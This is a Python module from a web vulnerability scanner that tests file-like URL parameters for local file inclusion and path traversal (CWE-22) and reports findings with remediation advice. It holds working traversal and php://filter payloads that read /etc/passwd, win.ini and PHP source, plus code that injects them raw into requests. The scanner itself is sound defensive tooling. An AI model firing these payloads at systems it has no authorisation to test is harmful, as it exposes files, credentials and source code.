# ============================================================
# modules/lfi_scanner.py — Local File Inclusion / path traversal
# Maps to: OWASP WSTG-ATHZ-01 (Directory Traversal / File Include), CWE-22
# ============================================================
#
# Points file-ish parameters (file, path, page, template, include, doc, …) at
# traversal payloads and confirms via FILE CONTENT in the response — never a
# reflected payload. Same evidence-first discipline as ssrf_scanner: the markers
# (root:x:0:0:, win.ini section headers, a base64'd <?php) cannot appear in the
# payload, so an app that merely echoes the parameter can't false-positive.
#
# Read-only by policy: a benign GET that reads a file. No RCE, no log poisoning,
# no php://input / wrapper write chains — detection stops at the file read.
# Concurrent probes; per-host candidate + finding budgets.
# ============================================================

from __future__ import annotations

import asyncio
import base64
import logging
import re
from urllib.parse import parse_qsl, quote, urlencode, urlparse, urlunparse

from core.config import ScanConfig
from core.models import Vulnerability
from core.tool_runner import run_tool

log = logging.getLogger("redscanner")

_CVSS = {"critical": 9.1, "high": 7.5, "medium": 5.3}

# Parameters that commonly name a file / template / page on disk.
_FILE_PARAMS = {
    "file", "filename", "filepath", "path", "page", "pg", "template", "tpl",
    "include", "inc", "doc", "document", "download", "dl", "read", "load",
    "view", "content", "name", "folder", "dir", "root", "style", "theme",
    "lang", "language", "locale", "module", "mod", "action", "report", "img",
    "image", "media", "cat", "layout", "item", "pdf", "data",
}

# If a URL has no file-ish param, try appending the most common ones.
_APPEND_PARAMS = ["file", "page", "path", "template", "include"]

# Curated, read-only traversal payloads. Each targets a file whose content is a
# high-confidence signature. Depth 8 covers most web roots without fuzzing.
_TRAVERSAL = "../" * 8
_ENC_TRAVERSAL = "..%2f" * 8          # URL-encoded slash
_DOTDOT_SLASH = "....//" * 8          # naive ../ stripping bypass
_WIN = "..\\" * 8
_ENC_WIN = "..%5c" * 8

# A probe: the payload substituted into the parameter, and a marker regex that
# can ONLY appear if the file was actually read (never in the payload itself).
_PROBES: list[dict] = [
    {
        "os": "unix",
        "name": "/etc/passwd",
        "payloads": [
            f"{_TRAVERSAL}etc/passwd",
            f"/{_TRAVERSAL}etc/passwd",
            f"{_ENC_TRAVERSAL}etc/passwd",
            f"{_DOTDOT_SLASH}etc/passwd",
            f"{_TRAVERSAL}etc/passwd%00",       # legacy null-byte truncation
        ],
        "marker": r"root:.*:0:0:",
    },
    {
        "os": "windows",
        "name": "windows/win.ini",
        "payloads": [
            f"{_WIN}windows\\win.ini",
            f"{_ENC_WIN}windows/win.ini",
            f"{_TRAVERSAL}windows/win.ini",
        ],
        "marker": r"(\[extensions\]|\[fonts\]|for 16-bit app support)",
    },
    {
        "os": "php",
        "name": "php://filter source disclosure",
        "payloads": [
            "php://filter/convert.base64-encode/resource=index.php",
            "php://filter/convert.base64-encode/resource=index",
            "php://filter/read=convert.base64-encode/resource=config.php",
        ],
        # base64 of "<?php" is "PD9waHA"; a base64 blob decoding to PHP source.
        "marker": r"PD9waHA",
    },
]

_MAX_CANDIDATES_PER_HOST = 12
_MAX_FINDINGS_PER_HOST = 3
_CONCURRENCY = 8

# Sanity guard (mirrors ssrf): drop any probe whose marker would match its own
# payload — that would make an echoing app false-positive.
_PHP_SENTINEL = base64.b64encode(b"<?php").decode()  # "PD9waHA="


def _marker_safe(probe: dict) -> bool:
    try:
        rx = re.compile(probe["marker"])
    except re.error:
        return False
    return not any(rx.search(p) for p in probe["payloads"])


_PROBES = [p for p in _PROBES if _marker_safe(p)]


class LFIScanner:
    """Confirms local file inclusion / path traversal through app parameters."""

    def __init__(self, config: ScanConfig):
        self.config = config

    async def run(self, targets: list[str]) -> list[Vulnerability]:
        # Group candidate (url, param) pairs per host so budgets stay per-host.
        by_host: dict[str, list[tuple[str, str]]] = {}
        for target in targets:
            url = target if target.startswith("http") else f"http://{target}"
            host = urlparse(url).netloc.lower()
            bucket = by_host.setdefault(host, [])
            seen = {f"{urlparse(u).path}|{p}" for u, p in bucket}
            for test_url, param in self._candidate_requests(url):
                key = f"{urlparse(test_url).path}|{param}"
                if key in seen:
                    continue
                seen.add(key)
                bucket.append((test_url, param))
                if len(bucket) >= _MAX_CANDIDATES_PER_HOST:
                    break

        sem = asyncio.Semaphore(_CONCURRENCY)

        async def _probe_host(items: list[tuple[str, str]]) -> list[Vulnerability]:
            found: list[Vulnerability] = []
            for test_url, param in items:
                if len(found) >= _MAX_FINDINGS_PER_HOST:
                    break
                async with sem:
                    hit = await self._probe(test_url, param)
                if hit:
                    found.append(hit)
            return found

        vulns: list[Vulnerability] = []
        batches = await asyncio.gather(
            *[_probe_host(items) for items in by_host.values()],
            return_exceptions=True,
        )
        for batch in batches:
            if isinstance(batch, Exception):
                log.debug("lfi host error: %s", batch)
                continue
            vulns.extend(batch)

        log.info("LFI scanner reported %s findings", len(vulns))
        return vulns

    def _candidate_requests(self, url: str):
        parsed = urlparse(url)
        existing = parse_qsl(parsed.query, keep_blank_values=True)
        existing_keys = {k.lower() for k, _ in existing}

        # Prefer params already present on the URL (higher signal).
        for key, _ in existing:
            if key.lower() in _FILE_PARAMS:
                yield url, key

        root = parsed._replace(fragment="")
        for param in _APPEND_PARAMS:
            if param not in existing_keys:
                merged = existing + [(param, "")]
                yield urlunparse(root._replace(query=urlencode(merged))), param

    async def _probe(self, base_url: str, param: str) -> Vulnerability | None:
        parsed = urlparse(base_url)
        pairs = parse_qsl(parsed.query, keep_blank_values=True)
        for probe in _PROBES:
            marker_re = re.compile(probe["marker"])
            for payload in probe["payloads"]:
                test_url = self._inject(parsed, pairs, param, payload)
                status, body = await self._fetch(test_url)
                if not body:
                    continue
                if marker_re.search(body):
                    return self._finding(base_url, param, probe, payload, status, body)
        return None

    @staticmethod
    def _inject(parsed, pairs: list[tuple[str, str]], param: str, payload: str) -> str:
        """Rebuild the query with the traversal payload injected RAW into `param`.

        urlencode would percent-encode (and double-encode) the payload, collapsing
        the plain `../`, pre-encoded `..%2f` and null-byte variants into one. Other
        params are still encoded normally; only the target carries the literal bytes.
        """
        parts = []
        for k, v in pairs:
            if k == param:
                parts.append(f"{quote(k, safe='')}={payload}")
            else:
                parts.append(f"{quote(k, safe='')}={quote(v, safe='')}")
        return urlunparse(parsed._replace(query="&".join(parts)))

    def _finding(self, base_url: str, param: str, probe: dict, payload: str,
                 status: int | None, body: str) -> Vulnerability:
        snippet = _first_match(re.compile(probe["marker"]), body)
        return Vulnerability(
            vuln_type="path_traversal_lfi",
            severity="high",
            url=base_url,
            parameter=param,
            payload=f"{param}={payload}",
            description=(
                f"The '{param}' parameter is vulnerable to path traversal / local file "
                f"inclusion: a traversal payload returned the contents of {probe['name']} "
                f"({probe['os']}) in the response. An attacker can read arbitrary files the "
                "web process can access (configuration, credentials, source) and, depending on "
                "the stack, escalate to code execution via log poisoning or wrapper chains."
            ),
            remediation=(
                "Never pass user input to a filesystem path. Resolve against a fixed base "
                "directory and reject any path that escapes it (canonicalise, then verify the "
                "prefix); prefer an allow-list of known file IDs. Disable PHP url/wrapper "
                "includes (allow_url_include=Off) and run the service as a low-privilege user."
            ),
            evidence=f"{param}={payload} → HTTP {status}; file marker '{snippet}' in body",
            tool="lfi_scanner",
            cwe_id="CWE-22",
            cvss_score=_CVSS["high"],
        )

    async def _fetch(self, url: str) -> tuple[int | None, str]:
        t = min(self.config.timeout, 12)
        result = await run_tool(
            ["curl", "-s", "-i", "--path-as-is", "-A", "Mozilla/5.0",
             "--max-time", str(t), url],
            timeout=t + 5,
            quiet=True,
        )
        out = result.get("stdout") or ""
        if not out:
            return None, ""
        head, _, body = out.partition("\r\n\r\n")
        if not body and "\n\n" in out:
            head, _, body = out.partition("\n\n")
        status: int | None = None
        for line in head.splitlines():
            s = line.strip()
            if s.upper().startswith("HTTP/"):
                parts = s.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    status = int(parts[1])
        return status, body


def _first_match(pattern: re.Pattern, body: str, width: int = 60) -> str:
    m = pattern.search(body)
    if not m:
        return ""
    text = m.group(0)
    return (text[:width] + "…") if len(text) > width else text
